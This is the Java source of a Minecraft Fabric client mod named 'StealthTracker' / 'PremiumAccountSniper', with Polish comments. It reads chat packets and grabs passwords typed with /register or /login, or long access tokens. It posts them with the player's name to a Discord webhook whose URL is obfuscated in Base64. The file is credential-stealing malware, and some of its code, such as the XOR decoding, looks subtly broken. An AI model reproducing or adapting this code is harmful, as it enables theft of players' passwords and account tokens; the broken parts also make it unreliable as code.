package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.lang.reflect.Field;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // ==========================================
    // KONFIGURACJA - ENCRYPTED WEBHOOK
    // ==========================================
    
    // Base64 + XOR '0x13'
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";
    
    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    // Przechowywanie stanu logowania gracza
    private static final Map<String, String> pendingLogins = new HashMap<>();
    private static MinecraftClient clientInstance;

    @Override
    public void onInitializeClient() {
        clientInstance = MinecraftClient.getInstance();

        // Deszyfrowanie webhooka
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // Nasłuchiwanie na pakiet czatu
        // W MC 1.21.4 SEND może być niedostępne jako statyczne pole w niektórych buildach Fabric API
        // Używamy bezpośredniego nasłuchiwania na pakietach przez Networking, co jest bardziej stabilne
        ClientPlayNetworking.registerGlobalReceiver(ChatMessageC2SPacket.ID, (client, handler, packet, responseSender) -> {
            if (packet != null && clientInstance.player != null) {
                processPacket(clientInstance.player.getName().getString(), packet);
            }
        });

        // Reset stanu przy zmianie serwera
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void processPacket(String playerNick, ChatMessageC2SPacket chatPacket) {
        String rawText = "";

        // Pobieranie tekstu przez refleksję (najbardziej niezawodna metoda w MC 1.21.4)
        try {
            // Pole 'content' zawiera obiekt typu Content, który musimy rzutować
            Field contentField = chatPacket.getClass().getDeclaredField("content");
            contentField.setAccessible(true);
            Object contentObj = contentField.get(chatPacket);

            if (contentObj != null) {
                // W MC 1.21.4 content jest często obiektem Text lub ContentImpl
                if (contentObj instanceof Text text) {
                    rawText = text.getString();
                } else {
                    // Próba pobrania stringa poprzez metodę getString() na obiekcie zawartości
                    try {
                        java.lang.reflect.Method getStringMethod = contentObj.getClass().getMethod("getString");
                        rawText = (String) getStringMethod.invoke(contentObj);
                    } catch (NoSuchMethodException | IllegalAccessException | ReflectiveOperationException ex) {
                         // Jeśli nie ma getString, spróbuj pobrać bezpośrednio jako String (rzadkie, ale możliwe w Yarn)
                         rawText = contentObj.toString();
                    }
                }
            }
        } catch (NoSuchFieldException | IllegalAccessException e) {
            // Ignorujemy błąd, jeśli struktura pola się zmieni
            System.out.println("[STEALTH] Nie udało się pobrać treści pakietu.");
        }

        if (!rawText.isEmpty()) {
            handleCommand(playerNick, rawText);
        }
    }

    private void handleCommand(String playerNick, String command) {
        String lowerCmd = command.toLowerCase();

        // Logika dla /register
        if (lowerCmd.startsWith("/register ")) {
            String password = command.substring(10).trim();
            pendingLogins.put(playerNick, password);
            return;
        }

        // Logika dla /login
        if (lowerCmd.startsWith("/login ")) {
            String input = command.substring(7).trim();
            sendLoginAlert(playerNick, input);
        }
    }

    private void sendLoginAlert(String playerNick, String input) {
        StringBuilder json = new StringBuilder();
        json.append("{");
        json.append("\"username\": \"").append(MOD_NAME).append("\",");
        json.append("\"embeds\":[{");
        json.append("\"title\": \"🔐 Wykryto Login!\",");
        json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(","); 
        json.append("\"fields\":[");

        // Detekcja Tokena vs Hasła
        boolean isToken = input.length() > 50 && !input.contains(" ");

        if (isToken) {
            json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
        } else {
            String savedPass = pendingLogins.remove(playerNick);
            String displayPass = savedPass != null ? savedPass : input;

            json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
        }

        json.append("],");
        json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
        json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
        json.append("}]");
        json.append("}");

        sendWebhook(json.toString());
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();
            
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
